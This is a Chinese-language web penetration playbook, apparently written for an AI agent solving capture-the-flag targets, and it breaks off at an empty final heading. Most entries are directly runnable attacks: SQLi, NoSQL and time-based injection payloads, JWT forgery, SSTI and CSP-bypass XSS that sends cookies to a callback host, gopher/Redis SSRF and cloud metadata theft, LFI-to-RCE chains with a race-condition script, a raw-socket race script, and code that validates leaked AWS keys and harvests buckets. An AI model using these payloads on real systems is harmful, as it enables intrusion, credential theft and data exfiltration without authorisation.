# Web 渗透模式手册（web_patterns）

本手册供 `search_docs` 按需检索，覆盖 Web 接口枚举、CLI 规范与注入/越权标准化排查顺序。每条自成一段，可直接执行。

## 接口枚举与 ffuf 规范（ffuf enumeration）
目录/参数枚举统一走 `bash_exec` 调 `ffuf`，字典 `/app/wordlists/common_web.txt`（约 3000 行，覆盖常见 API 路径、管理后台、备份文件与查询参数）。规范参数：`ffuf -u http://TARGET/FUZZ -w /app/wordlists/common_web.txt -t 20 -maxtime 25 -mc 200,204,301,302,307,401,403,405 -s`。铁律：`-t ≤ 25`、`-maxtime ≤ 25`（适配 bash_exec 30s 默认超时）；软 404 场景加 `-ac` 自动校准；参数爆破加 `-fs <基准大小>` 过滤；响应大时优先 `-mc` 白名单。前端路由从 JS 抓：`curl -s <js> | grep -oE '"/[a-zA-Z0-9_/.-]+"'`。

## sqlmap 非交互快检约束（sqlmap batch constraints）
注入快检必须 `--batch` 且严格限速：`sqlmap -u "http://TARGET/item?id=1" --batch --threads=3 --level=2 --risk=1 --timeout=8 --retries=1 --time-sec=2 --flush-session --technique=BEU`。铁律：严禁省略 `--batch`（交互式会挂死）；`--threads ≤ 5`；禁止无目标的全库 dump（超 120s 被进程组强杀）；拿到库名/表名后定向 `--tables` / `--dump -T users --stop=10`。盲注优先自写 `python_exec` 二分脚本（`save_name` 复用），比 sqlmap 更省轮次。

## batch_probe 批量探测原语（batch_probe fuzz_payloads race_burst）
多载荷差异探测首选 `batch_probe(action="fuzz_payloads", url="...", payloads=[20~30 个变体], session_name="已登录罐")`：支持 `{FUZZ}` 占位与 `param_name`+`param_in`（query/form/json/header/path）注入位，一次并发测完并按「状态码/长度/location/特征」自动聚类（≤8 种长度时精确聚类，否则 100 字节分桶），回显含 Flag 会直接报 `[FLAG_HIT]`；完整明细落 `[full_log_path]` 可 `code_inspect read_lines` 精读。竞态并发首选 `batch_probe(action="race_burst", url="...", burst=20, session_name=...)`：同步屏障齐射 ≤30 请求，输出状态分布与差异组（G1..G6），异常长度组即竞态命中点。两者均自动复用 `http_client` 同名 `session_name` Cookie——黑板 `auth_sessions` 已有罐时直接传，不重复登录。

## SQLi 盲注二分提取（SQLi blind binary search）
判 oracle 类型（报错/布尔/延时）后，`python_exec` 用 httpx AsyncClient 按 ASCII 32-126 折半逐字符提取（每字符约 7 请求），脚本 `save_name` 存入 custom_scripts_dir 跨题复用；禁止逐轮手猜。Allowlist/WAF 绕过按序轮换：URL 编码 → 双重 URL 编码 → `/**/` 注释插值 → 大小写混写 → 等价函数（`MID/SUBSTR/LEFT`）→ HPP 参数污染（`?id=1&id=1'`）→ chunked 分块。

## JWT 鉴权绕过测试顺序（JWT auth bypass testing jku jwks alg）
`python_exec` + pyjwt 免验解码 Header/Payload；依次验证：`alg=none` 空签名、RS256→HS256 公钥混淆、`kid` 路径穿越（`../../dev/null` 空密钥）、`jku`/`x5u` 注入（配 `callback_listener` 验证回连）、弱密钥词表爆破。命中后换角色 claim 重放全部路由。

## 模板注入与反序列化（SSTI deserialization）
SSTI 探测载荷：`{{7*7}}` / `${7*7}` / `<%=7*7%>` / `#{7*7}` 定引擎（Jinja2/Twig/Freemarker/Pug/ERB），沙箱过滤用 `attr()` / `request.args` / `__globals__` 间接属性访问。反序列化按报错/头定栈：PHP 检查 `unserialize()` / `phar://` 包装器（`python_exec` 生成精确长度 `O:ClassName:...` 串，注意私有属性 `\x00ClassName\x00prop` 需 URL 编码）；Python 检测 Base64 `gASV...` pickle 魔数与 `yaml.load` 不安全调用；Java 关注 ysoserial gadget 链特征。

## SSRF XXE 盲 XSS 外带验证（OOB callback_listener）
盲打外带统一流程：`callback_listener(action="start")` 获取可达回调 URL → 注入 payload（SSRF 打内网/元数据、XXE 带外实体、XSS `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))`）→ `callback_listener(action="poll")` 收证据。DOM XSS 与管理员 Bot 场景优先 `browser_inspect`（`navigate`+`js_expr`）确认真实 DOM 与 Cookie。

## 权限越界与业务逻辑（IDOR business logic）
多角色 `http_client` `session_name` 罐（`user`/`admin` 各一）交叉重放：换 id/角色/对象引用测水平→垂直越权；业务逻辑测负数、跳步、改价改量；并发竞争用 `python_exec` AsyncClient/多线程打双花/限购/TOCTOU。每个端点登记黑板 `target`（`surface_type=http_route`，`untested→probing→exploited|dead`）。

## 多 Flag 节奏（multi-flag rhythm partial flag accepted lateral）
`PARTIAL FLAG ACCEPTED` 表示还有 Flag：子域、其他角色、管理面板、API 各自藏分；回黑板目标清单挑下一个未测节点；每发现用工具实证后才 `submit_flag`。

## 服务端 XSS 与校验 Bot 迭代绕过（XSS filter bypass bot iteration）
先判定场景再选武器：目标自带校验 Bot 且提交后直接回显「过滤提示/报错/Flag」→ 用 `batch_probe fuzz_payloads` 一次并发提交 20+ 标签与事件变体，按聚类结果定位存活上下文，再用 `http_client`/`python_exec` 逐轮精调——标签换型（`<script>`→`<img>`→`<svg>`→`<details open>`→`<math>`），事件属性换型（`onerror`→`onload`→`onanimationstart`→`ontoggle`），变形（大小写混排、双重 URL 编码、`<svg><script>` 嵌套、换行/制表符拆分 `<scr\tipt>`、编码字符集混淆），每次只改一个变量并对比回显差异；**不要盲目干等 `callback_listener`**。只有当场景是「外部 Admin Bot 访问你的链接」或「DOM XSS 需真实浏览器确认」时，才用 `callback_listener start` → 注入 `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))` → `poll` 收 Cookie，DOM 场景配 `browser_inspect navigate` + `js_expr`（`document.cookie`）确认真实渲染与过滤结果。

## 文件包含 LFI 与上传伪协议联动（LFI upload chain pseudo-protocol）
相对深度探测：`../../../../etc/passwd` 逐级增减 `../` 层级观察报错变化；绝对路径被拒时改用相对穿越探针（`..//..//` 双重斜杠、`....//`）与常见 Web 路径锚点（`/var/www/html`、`/app`、`/proc/self/environ`、日志路径）确认读写边界。上传绕过按层推进：后缀白名单（双后缀 `.php.jpg`、`.pht`/`.phtml`、大小写、空格/点结尾）→ MIME 校验（改 `Content-Type`）→ 内容/魔数校验（PNG 头 + PHP 代码、`GIF89a` 前缀）。LFI 升级链：日志投毒（污染 User-Agent 后包含日志文件）→ `/proc/self/environ` → `php://filter/convert.base64-encode/resource=` 读源码 → `phar://` 反序列化；上传与包含联动时先确认上传文件的落盘路径与包含点的相对关系再组装利用。

## 隐藏入口快速枚举（hidden endpoints enumeration）
常规字典扫描之外的高命中顺序：① `robots.txt`、`sitemap.xml`；② 下载全部 JS 后 `grep -oE '"/[a-zA-Z0-9_/.-]+"'` 提取硬编码端点，同时看注释里的版本号/开发者提示/接口占位；③ 探测隐藏注册、密码重置、账号恢复参数（`?debug=`、`?source=`、`?backup=`、`?admin=`）；④ 检查 Cookie 字段签名与序列规律（Base64 序列化字段、递增 ID、可预测 token）用于伪造会话/越权；⑤ 备份文件族（`index.php.bak`、`.git/`、`www.zip`、`config.php~`）用 `ffuf` 常见后缀字典补充。HTML 结构化解析**已装 `lxml`**（比 requests 内置解析器更快更稳）：`python_exec` `from lxml import html; t = html.fromstring(resp.text); links = t.xpath('//a/@href')`，同法提取 `//form/@action`、`//input/@name`、`//script/@src` 与 HTML 注释 `//comment()`，判定：xpath 返回非空列表即新端点线索，仍须 `http_client`/`bash_exec` 实证可达再入拓扑。这类隐藏入口常对应 Deprecated Developers / URL Bookmarks / Auth / Trading Platform 类题型的失分点。

## 默认配置与备份导出文件路径矩阵（default configuration backup files web.config settings.py .git .bak export endpoint）
- **触发信号**：Web 入口无已知凭据/无注入点，或有版本号/注释/调试页等源码泄露线索；默认配置与公开存储排在爆破前（优先级见 cloud_lateral_source「有界命令纪律」节逻辑面清单）。
- **依赖**：`ffuf -w /app/wordlists/common_web.txt -t 20 -maxtime 25`、`curl -s --max-time 10`、`code_inspect read_lines`（下载后精读）；探测前先打 3~5 个不存在路径建软 404 基线，只跟进与基线有差异的响应。
- **路径矩阵**（按栈分组逐组探测，全参数化）：① 通用备份：`/backup`、`/backups`、`/db.sql`、`/dump.sql`、`/www.zip`、`/web.zip`、`/site.tar.gz`、`/html.zip`、`index.php.bak`、`config.php.bak`、`*.swp`、`*~`；② 版本控制/系统泄露：`/.git/config`、`/.git/HEAD`、`/.svn/entries`、`/.DS_Store`、`/.idea/workspace.xml`；③ Java/.NET：`/WEB-INF/web.xml`、`/WEB-INF/classes/application.properties`、`/WEB-INF/classes/db.properties`、`/actuator/env|heapdump|mappings`、`/web.config`、`/Web.config`、`/bin/`、`/trace.axd`；④ Python：`/settings.py`、`/app/settings.py`、`/config.py`、`/requirements.txt`、Django debug 404 页（直泄 settings 与路径）；⑤ PHP：`/.env`、`/.env.bak`、`/phpinfo.php`、`/composer.json`；⑥ 导出/调试接口：`/export`、`/api/export`、`/admin/export`、`/api/v1/export`、`/swagger`、`/swagger-ui.html`、`/v2/api-docs`、`/openapi.json`、`/graphql`、`/druid/index.html`。
- **成功 oracle**：响应 200 且 body 超出软 404 基线——`web.config` 返回 `<configuration>` XML、`.git/config` 返回 `[core]`、`.env` 返回 `KEY=VALUE` 行、`settings.py` 返回 Python 源码、`heapdump`/`/api-docs` 为大体积 JSON。命中后 `code_inspect` 找 DB/JWT/SMTP 凭据与内部路由，凭据记 `fact` 并入凭据复用矩阵（cloud_lateral_source「状态持续管理」节）；`/.git/config` 命中后逐对象 `curl http://<TARGET>/.git/objects/<2位>/<38位hex>` 下载 + `python_exec` zlib 解包重建源码（不假设 git CLI 可用）。
- **鉴权逻辑排查清单**（拿到源码/泄露文件后同轮做）：`code_inspect search` `middleware|@app\.route|login_required|require_|permitAll|anonymous|whitelist`——找未挂鉴权中间件的路由（`/api/*` 直挂、debug/health/export 例外放行）、JWT secret 硬编码、签名校验只验 sign 不验 user/路径、OPTIONS/HEAD 放行旁路、`/admin/*` 与 `/api/admin/*` 双路由鉴权不一致。
- **失败停损**：`ffuf` 一轮无差异组 → 换攻击面；同一面 2~3 步无新证据即 `rule_out`（纪律同 cloud_lateral_source R-1 节）；**oracle 未建立（无差异基线）前禁止长字典穷举**。

## XSS CSP 策略绕过与 Bot 交互（XSS CSP bypass nonce hash jsonp base dom clobbering unsafe-eval）
触发指纹：响应头含 `Content-Security-Policy` 或控制台报 `Refused to execute inline script`（无 CSP 直接 XSS 免绕）。工具：`http_client`/`curl -sI` 抓头全文解析、`batch_probe fuzz_payloads` 扫变体、`callback_listener` 收外带、`browser_inspect navigate` 复现 Bot 渲染。按 `script-src` 缺口顺序突破：① `'unsafe-inline'` → 直接 `<script>`；② `'unsafe-eval'` → `<script>Function("alert(1)")()</script>` 或老版 `angular.js` `{{constructor.constructor('alert(1)')()}}` 配 `ng-app`；③ 白名单域（`cdn.jsdelivr.net`、`ajax.googleapis.com`、`www.google.com/complete/search`）→ JSONP 回调 `<script src="https://<域>/<path>?callback=alert(1)">`（可用 `ffuf` 枚举白名单域 JSONP 路径）；④ `nonce` 劫持 → 检查页面已带 `nonce=` 脚本或 `innerHTML` 同文档继承，`strict-dynamic` 配 `document.write('<script src=//<回调>>')`；⑤ `base-uri` 缺失 → `<base href="//<回调域>/">` 劫持相对脚本加载；⑥ DOM Clobbering → `<a id=x><a id=x name=y>` 或 `<form id=x><input name=id>` 劫持全局变量与 `getElementById`。外带统一 `callback_listener start` → `<img src="http://<回调>/c?d="+encodeURIComponent(document.cookie)>` → `poll`。成功：alert 回显、Bot 返回 Flag 或 `poll` 收到 Cookie；`Refused` 连续 3 变体无差异记 `dead`。

## NoSQL 与 MongoDB 注入盲注（NoSQL injection MongoDB $ne $regex $where blind auth bypass）
触发指纹：登录/查询接口吃 JSON body 或表单数组参数，报错含 `Mongo`/`Mongoose`/`$`，或 `username[$ne]=` 生效。入口探针：`batch_probe fuzz_payloads` 并发投 `{"$ne":""}`、`{"$gt":""}`、`{"$regex":".*"}`、`{"$where":"1==1"}`、登录绕过 `{"username":{"$ne":"x"},"password":{"$ne":"x"}}` 与表单 `username[$ne]=x&password[$ne]=x`；轮换 `param_in`（`json`/`form`/`query`）防单路解码遗漏。盲注用 `python_exec`（`save_name` 复用）：`$regex` 逐字符二分 `{"username":{"$regex":"^a"}}` → `^[abc]`（每字符 ≤5 请求）或 `$where` `{"$where":"this.password[0]=='a'"}`，按状态码/长度/回显词二值收敛。WAF 拦 `$` 时改 `%24ne`、Unicode `\u0024ne`、HPP `?username[$ne]=` 或 `$eq` 等价替换。登录后换 `role`/`isAdmin` claim 扫全路由，或以 `{"collection_name":{"$regex":"flag"}}` 探测目标集合。成功：绕过获非空 session/Flag 或逐字符布尔差异稳定；3 轮无差异排除 NoSQL 转 SQLi。

## SSRF 协议清单与内网指纹（SSRF gopher dict file protocols intranet fingerprint）
URL 可控入口（导入/预览/webhook/图片代理）先 `callback_listener start` → 外带 `http://<回调>/probe` 确认可达，再按协议降级链探测：`file:///etc/passwd`、`dict://127.0.0.1:6379/INFO`（Redis）、`gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a`（Redis 写 shell / cron）、`gopher` 打 FastCGI（`/var/run/php-fpm.sock` + FCGI 包构造）、`tftp://`、`jar:file://`（Java）。内网指纹按端口特征判服务：6379 Redis（`-ERR` 开头）、27017 Mongo（响应含 `It looks like`）、5432 Postgres、11211 Memcached（`STAT`）、9200 ES（`cluster_name`）。云元数据：`http://169.254.169.254/latest/meta-data/`（AWS）、`http://metadata.google.internal/computeMetadata/v1/`（需 `Metadata-Flavor: Google` 头，用重定向绕——SSRF 到 302 跳元数据）。绕 host 白名单：`0.0.0.0`、`[::]`、`127.1`、`127.0.0.1.nip.io`、DNS rebinding（`rebind.network`）、重定向 302 跳板。成功判定：poll 收到内网响应或元数据 token；host 校验无差异 3 变体记 `dead`。

## LFI 会话与进程描述符补链（LFI session upload_progress proc self fd pearcmd）
LFI 有包含点但无文件上传落盘路径时的补链顺序：① `php://filter/convert.base64-encode/resource=<文件>` 先读源码定位路径与过滤函数；② `/proc/self/environ`（User-Agent 塞 PHP 代码）与 `/proc/self/fd/N`（N=1~30 遍历，常见 5~12 为请求日志/access log 句柄）直接 RCE，用 `batch_probe fuzz_payloads` 并发枚举 fd；③ `session.upload_progress` 竞态包含：`http_client` 先 POST 带 `PHP_SESSION_UPLOAD_PROGRESS=<?php system('id');?>` 且并发上传（`race_burst` 或 `python_exec` 多线程），同时 LFI 点包含 `/tmp/sess_<PHPSESSID>`，session 文件在请求结束即清所以要同步打；④ `pearcmd.php`（`/usr/local/lib/php/pearcmd.php` 存在时）：`?+config-create+/<?=system('id')?>+/tmp/shell.php` 写文件后包含落盘 shell；⑤ 日志投毒：污染 `User-Agent` 后包含 `/var/log/nginx/access.log` 或 `/var/log/apache2/error.log`。成功判定：包含点回显命令输出或 shell 可访问；各链 3 次无果记 `dead` 换下一条。

## 时间盲注方言与自动化骨架（blind sqli time based sleep benchmark pg_sleep binary search）
延时 oracle 判定：`batch_probe fuzz_payloads` 并发投方言载荷观察耗时聚类——MySQL `SLEEP(5)`/`BENCHMARK(5000000,MD5(1))`、PostgreSQL `pg_sleep(5)`、MSSQL `WAITFOR DELAY '0:0:5'`、Oracle `dbms_pipe.receive_message(('a'),5)`、SQLite `randomblob(200000000)`；WAF 拦关键字用等价写法 `SLEEP(5)/*'/*x*/'*/`、`sleep(5)` 大小写、`sleep\0(5)`。自动化骨架（`python_exec`、`save_name` 复用）：httpx AsyncClient 单会话顺序测（延时函数禁并发，防干扰计时），每字符 ASCII 二分 7 请求，基线耗时先测 3 次取均值，`t>基线+4s` 判真；网络抖动大时改条件布尔盲注（回显差异）优先。无回显无延时的完全盲注走 `callback_listener` DNS/HTTP 外带（Windows `xp_dirtree '\\<回调>\a'`、MySQL `LOAD_FILE(CONCAT('\\\\',(SELECT pwd),'.<回调>\\x'))` 需 SMB，Linux 环境用 `INTO OUTFILE` 写到可 HTTP 读路径）。成功判定：耗时差异稳定可提取数据；3 轮计时无规律排除改布尔。

## LFI session upload_progress 有界条件竞争（PHP_SESSION_UPLOAD_PROGRESS race LFI tmp sess script skeleton）
- **触发信号/前置条件**：已确认 LFI 包含点、`session.upload_progress.enabled=On`（须由 `phpinfo` 或源码证实，禁止默认假设）且 `/tmp/sess_<PHPSESSID>` 可读；先用 `php://filter` 确认实际 LFI 参数名与 session 路径。session 文件在请求结束即清空，手工单次 `curl` 几乎必败。
- **真实依赖**：`python_exec`、已装 `httpx` 与标准库 `threading/time`；`save_name` 固化脚本，会话可复用 `http_client` 同名罐 Cookie。
- **参数化 payload**：`<TARGET>`、`<LFI_PATH>`、`<UPLOAD_PATH>`、`<SID>`、`<LFI_PARAM>`、`<COMMAND>`、`<EXPECTED_OR>` 均按目标替换；`<EXPECTED_OR>` 是命令成功时应产生的可区分输出。写入字段 `PHP_SESSION_UPLOAD_PROGRESS=<?php echo 'X_MARKER_BEGIN'; system('<COMMAND>'); echo 'X_MARKER_END';?>`，Cookie 为 `PHPSESSID=<SID>`。
- **可执行步骤**：写线程向 `<UPLOAD_PATH>` 循环 POST multipart；读线程以 `params={LFI_PARAM: "/tmp/sess_" + SID}` 并发包含 session。共享 `Event` 命中即停，并设置 25 秒 deadline、每线程 200 次与有界 join：
```python
import threading, time, httpx
BASE, UPLOAD, LFI, SID = "<TARGET>", "<UPLOAD_PATH>", "<LFI_PATH>", "<SID>"
LFI_PARAM, COMMAND, EXPECTED_OR = "<LFI_PARAM>", "<COMMAND>", "<EXPECTED_OR>"
BEGIN, END = "X_MARKER_BEGIN", "X_MARKER_END"
hit = threading.Event(); deadline = time.monotonic() + 25
payload = "<?php echo 'X_MARKER_BEGIN'; system('" + COMMAND + "'); echo 'X_MARKER_END';?>"
def writer():
    for _ in range(200):
        if hit.is_set() or time.monotonic() >= deadline: break
        try:
            httpx.post(BASE + UPLOAD, files={"f": ("x.txt", b"a")},
                data={"PHP_SESSION_UPLOAD_PROGRESS": payload},
                cookies={"PHPSESSID": SID}, timeout=3)
        except httpx.HTTPError: pass
def reader():
    for _ in range(200):
        if hit.is_set() or time.monotonic() >= deadline: break
        try:
            r = httpx.get(BASE + LFI, params={LFI_PARAM: "/tmp/sess_" + SID},
                cookies={"PHPSESSID": SID}, timeout=3)
            start = r.text.find(BEGIN)
            end = r.text.find(END, start + len(BEGIN)) if start >= 0 else -1
            if start >= 0 and end > start:
                output = r.text[start + len(BEGIN):end].strip()
                if output and EXPECTED_OR in output and COMMAND not in output:
                    print(r.text); hit.set(); break
        except httpx.HTTPError: pass
threads = [threading.Thread(target=writer, daemon=True) for _ in range(4)] + [threading.Thread(target=reader, daemon=True) for _ in range(6)]
for t in threads: t.start()
for t in threads:
    remaining = deadline - time.monotonic()
    if remaining <= 0: break
    t.join(timeout=min(1.0, remaining))
print("RACE_HIT=" + str(hit.is_set()))
```
- **成功 oracle**：`RACE_HIT=True` 仅当起止标记均存在且顺序正确、标记间命令输出非空、输出包含 `<EXPECTED_OR>` 且不包含 `<COMMAND>` 字面量；同时满足后才可固化参数并独立重放。字段回显、只有静态标记、错误顺序或 `RACE_HIT=False` 均不算成功。
- **失败判定/假阳性排除**：以错误 SID 作负对照；只回显 payload/`system('<COMMAND>')`、只有 `X_MARKER_BEGIN/END` 或缺少 `<EXPECTED_OR>` 时必须不命中。连接异常先按环境失败处理，不能当竞态策略失败。
- **止损边界**：总 deadline 25 秒、每线程 200 次、单请求 3 秒、daemon 线程与 `join(timeout=min(1.0, remaining))`，`python_exec timeout_sec<=30`；到时禁止加线程、长 sleep 或取消上限续试。
- **回退路径**：无 `session.upload_progress` 时转 `/proc/self/fd/N`、日志投毒、`pearcmd.php`；有 LFI 但无法竞态时转 `php://filter` 读源码/配置、其他上传落点或鉴权逻辑，并记录 `tried/observed/excluded`。

## 单包末字节竞态同步骨架（single packet last byte race TOCTOU raw socket race_burst barrier）
触发指纹：兑换码/优惠券/限购/余额转账类 TOCTOU 接口，`batch_probe race_burst` 齐射后状态分布无差异组（N 路全部同状态码同长度）或仅偶发 1~2 次命中——race_burst 的同步是应用层 `Event` 屏障整请求齐发，每连接建连/TLS 握手抖动带来毫秒级离散，且 burst ≤30、无法预热连接后留尾字节，极窄竞态窗口打不齐。此时改 `python_exec` 裸 socket 末字节同步：全部连接先发「除末 26 字节外的完整请求」（服务端因 Content-Length 不足只缓存不解析），再一个紧密循环补发末 26 字节，把 N 路触发时刻压到近似同拍。依赖：`python_exec` 标准库 socket（HTTPS 场景 `ssl.wrap_socket` 包一层后同法）；`<TARGET>`/`<PATH>`/`<CODE>`/`<USER>` 全参数化占位。骨架（`save_name` 复用，`timeout` 内收敛）：
```python
import socket, time
HOST, PORT, PATH = "<TARGET>", 80, "<PATH>"           # HTTPS: s = ssl.wrap_socket(s) 后同法
N, TAIL = 20, 26                                       # 并发路数 / 留尾字节数（26 为经验值）
BODY = "code=<CODE>&user=<USER>"                       # 竞态载荷；长度须 >= TAIL，不足加无关键凑长
req = (f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\n"
       "Content-Type: application/x-www-form-urlencoded\r\n"
       f"Content-Length: {len(BODY)}\r\nConnection: close\r\n\r\n{BODY}").encode()
head, tail = req[:-TAIL], req[-TAIL:]                  # 末 26 字节留到齐射时补发
socks = []
for _ in range(N):
    s = socket.create_connection((HOST, PORT), timeout=5)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(head); socks.append(s)
time.sleep(1.5)                                        # 等 head 全部落地被服务端缓存（请求不完整不解析）
for s in socks: s.sendall(tail)                        # 紧密循环补发尾字节，N 路离散≈同拍
for i, s in enumerate(socks):
    s.settimeout(5); print(i, s.recv(1024)[:160]); s.close()
```
成功判定 oracle：N 路响应出现恰好 1 个成功状态（200/成功文案/Set-Cookie 会话）+ N-1 个失败（409/`already`/`duplicate` 文案），或共享资源计数仅 +1——单赢家分布即竞态命中，立即固化参数重放收 Flag。失败停损/回退：3 轮仍无差异组 → 记 `rule_out` 本竞态窗口；回退顺序为 race_burst（burst 拉满 30）→ 换攻击面（服务端幂等键/上限逻辑/其他参数位）。注意：留尾必须切进 body（BODY ≥26 字节），只留头部 CRLF 会被部分服务器提前解析导致同步失效；`tail` 补发前若任一 socket 已被服务端超时关闭（`BrokenPipeError`），缩短 sleep 或降 N 重试。

## S3 对象存储凭据泄露与内部路由串联（S3 aws credentials sts bucket enum internal api）
排查链：① 拿到疑似凭据（env 泄露 `.env`/`appsettings`/`.aws/credentials`/JS 里的 `AKIA...`）先验活——**已装 boto3**：`python_exec` `import boto3; boto3.Session(aws_access_key_id=<AK>, aws_secret_access_key=<SK>, aws_session_token=<TOKEN>).client("s3").list_buckets()`（InvalidAccessKeyId/AccessDenied 差异区分 AKI 无效与权限不足，可用 sts get_caller_identity 验身份；对象级收割用 boto3 `list_objects_v2`（NextContinuationToken 分页翻尽）+ `get_object(...)['Body'].read()` 读关键对象，AccessDenied（403）≠凭据无效，是桶/对象级策略——换前缀/换桶枚举，口径与 cloud_lateral_source.md boto3 节一致）；aws CLI 二进制仍**未装，勿调 `aws` 命令**。手签 SigV4（下）保留为对照与无 boto3 场景备选，统一标准库 `hmac`/`hashlib` 签名 + 已装 `httpx` 发请求（脚本 `save_name` 复用）：

```python
# SigV4 手签验活/列桶；<TARGET>=S3 host、<BUCKET>、<AWS_REGION>、<ACCESS_KEY>/<SECRET_KEY>/<SESSION_TOKEN> 均为占位符，从泄露凭据代入
import hashlib, hmac, httpx, datetime
from urllib.parse import quote
def s3_req(method, path, host, region, ak, sk, token="", payload=b"", query=""):
    now = datetime.datetime.now(datetime.timezone.utc)  # 时钟偏差校验要求真实当前时间，勿写死
    amz_date, date = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    ph = hashlib.sha256(payload).hexdigest()
    hdrs = [("host", host), ("x-amz-content-sha256", ph), ("x-amz-date", amz_date)]
    if token: hdrs.append(("x-amz-security-token", token))
    sh = ";".join(k for k, _ in hdrs)
    canonical_uri = quote(path or "/", safe="/-_.~")
    pairs = []
    for item in query.split("&") if query else []:
        key, _, value = item.partition("=")
        pairs.append((quote(key, safe="-_.~"), quote(value, safe="-_.~")))
    canonical_query = "&".join(f"{k}={v}" for k, v in sorted(pairs))
    canon = method + "\n" + canonical_uri + "\n" + canonical_query + "\n" + "".join(f"{k}:{v}\n" for k, v in hdrs) + "\n" + sh + "\n" + ph
    scope = f"{date}/{region}/s3/aws4_request"
    ts = f"AWS4-HMAC-SHA256\n{amz_date}\n{scope}\n" + hashlib.sha256(canon.encode()).hexdigest()
    k = hmac.new(b"AWS4" + sk.encode(), date.encode(), hashlib.sha256).digest()
    for part in (region, "s3", "aws4_request"): k = hmac.new(k, part.encode(), hashlib.sha256).digest()
    sig = hmac.new(k, ts.encode(), hashlib.sha256).hexdigest()
    h = {k: v for k, v in hdrs if k != "host"}
    h["Authorization"] = f"AWS4-HMAC-SHA256 Credential={ak}/{scope}, SignedHeaders={sh}, Signature={sig}"
    url = f"https://{host}{canonical_uri}" + (f"?{canonical_query}" if canonical_query else "")
    return httpx.request(method, url, headers=h, content=payload, timeout=10)
r = s3_req("GET", "/<BUCKET>/", "<TARGET>", "<AWS_REGION>", "<ACCESS_KEY>", "<SECRET_KEY>", "<SESSION_TOKEN>")  # 无临时 token 时 SESSION_TOKEN 传空串 ""，不要传占位字符串
# list-type 变体：s3_req(..., query="list-type=2")；query 传未编码键值，函数统一编码、排序并参与签名
print(r.status_code, r.text[:500])
```

成功判定 oracle：200 且 body 为 `ListBucketResult`/JSON 桶列表 → 凭据有效（身份即确认），继续逐桶 GET 对象找备份/导出/上传目录读 Flag/配置；`InvalidAccessKeyId` → 凭据无效换源；`AccessDenied`/`SignatureDoesNotMatch` → 改试 `query="list-type=2"`、换 `<BUCKET>` 变体再判。所有 query 键值必须经上面统一编码、排序并进入 canonical query，禁止签名后另拼 URL。失败停损：同一凭据 3 种路径（根列桶/指定桶/list-type 变体）均 SignatureDoesNotMatch → 记 `rule_out` 该凭据转下一条泄露源。`ssrf` 场景从 `169.254.169.254` IAM 角色接口拿临时凭据后同链打（见 SSRF 节）。④ 串联内部 API：凭据/桶名常是内部服务的配置 — 从泄露的配置文件 `code_inspect search` 提内部域名/端口/路由（`/internal/`、`/api/admin/`），逐条 `http_client` 验证并挂 `target` 节点；桶里拿到的 `.env` 再喂回 ① 形成新凭据链。⑤ 凭据→内网接口→越权重放链（权限联动验证路线）：对每条泄露凭据按序换装三头格式重放内网路由——`Authorization: Bearer <token>`、`X-Api-Key: <key>`、`X-Internal-Auth: <secret>`（先 `batch_probe fuzz_payloads` 对一条探测路由并发试三种头位）；低权会话 + 高权凭据头组合测垂直越权（普通用户 Cookie + admin token 头并投），改 `id/userId/tenant` 参数横向枚举他人对象；桶内 DB dump/JWT_SECRET 直接 `python_exec` 伪造 admin 签名 session 回打 Web 路由。每步实证后才记 `verified`。

## 自定义 Header 签名校验架构级推理（custom header signature hmac reasoning priority）
**架构级推理优先于暴力枚举：明令禁止无依据暴力枚举数万密钥或 HMAC 候选**。推理优先级清单：① 先扒前端 JS：`curl` 拉全部 JS 后 `code_inspect search` 搜 `signature|sign|hmac|md5|sha256|timestamp|nonce`，定位签名生成函数并 `python_exec` 复现（密钥硬编码、纯时间戳+md5、token+nonce 拼接是三大常态）；② 常见组合按序试：`md5(token+ts)`、`md5(md5(body)+ts)`、`sha256(path+ts+secret)`、`hmac-sha256(key=secret, msg=ts+path)`——用泄露源码或 debug 响应差分反推拼接顺序；③ 查泄露源码/配置（备份文件族、git 泄露、heapdump、env）找 `SECRET`/`SIGN_KEY`；④ 服务端报错差分：故意改时间戳/删字段观察报错文案顺序推断校验项。命中后脚本化生成签名 `save_name` 复用打全部受保护路由。JS 无签名逻辑且无源码时改攻其上游（获取合法 token 的入口）而非爆破。增密线索：JS 混淆时搜 `CryptoJS|jsencrypt|generateSign|axios.interceptors|window.requestSign` 定拦截器；时间窗校验差分——重放 5 分钟前旧签名回「签名过期」即证明 `ts` 参与摘要；sourcemap/webpack chunk 未删时 `code_inspect read_lines` 直接还原生成函数。

## 多 Flag 目标横向收割规范（multi flag lateral harvest checklist）
拿到首个（或部分）Flag 后立即横向拉网，**严禁停留在同一旧利用点重复提交**——旧利用点已验证成功即整体 `rule_out` 不再重跑。固定横向顺序：① 权限分级接口 → ② 环境变量/邻近服务端口 → ③ 数据库其余库表 → ④ 源码其余控制器路由 → ⑤ 容器内隐藏目录。逐条落地：① 当前会话探测 admin/root 版同路由（`/admin/*`、`role` 参数、管理 API、`X-Role` 头）；② `env` 全读、`ss -tlnp` 看邻近端口，每个新服务/新凭据建新 `TargetNode` 立即打；③ `information_schema.tables` 逐表 dump 头 10 行、`ffuf` 补 `.bak/.sql/.zip` 备份；④ 路由表全列（`/actuator/mappings`、`urlpatterns`、JS 提取）逐个 `untested` 挂账逐个试；⑤ `/opt`、`/root`、`/var/backups`、`/tmp`、docker.sock 挂载与隐藏目录直读。ledger 联动纪律：每收一枚先 `query_ledger(section="flags")` 确认未提交过再 `submit_flag`（防重复提交扣分）；每轮横向动作写黑板 `fact` 保证跨 CHAP 持久；`PARTIAL FLAG ACCEPTED` 回响即强制触发本规范，不逐项执行完不回 Reasoner 报告。

## XSS Bot 判定信号与场景判别（xss bot detection signals callback echo）
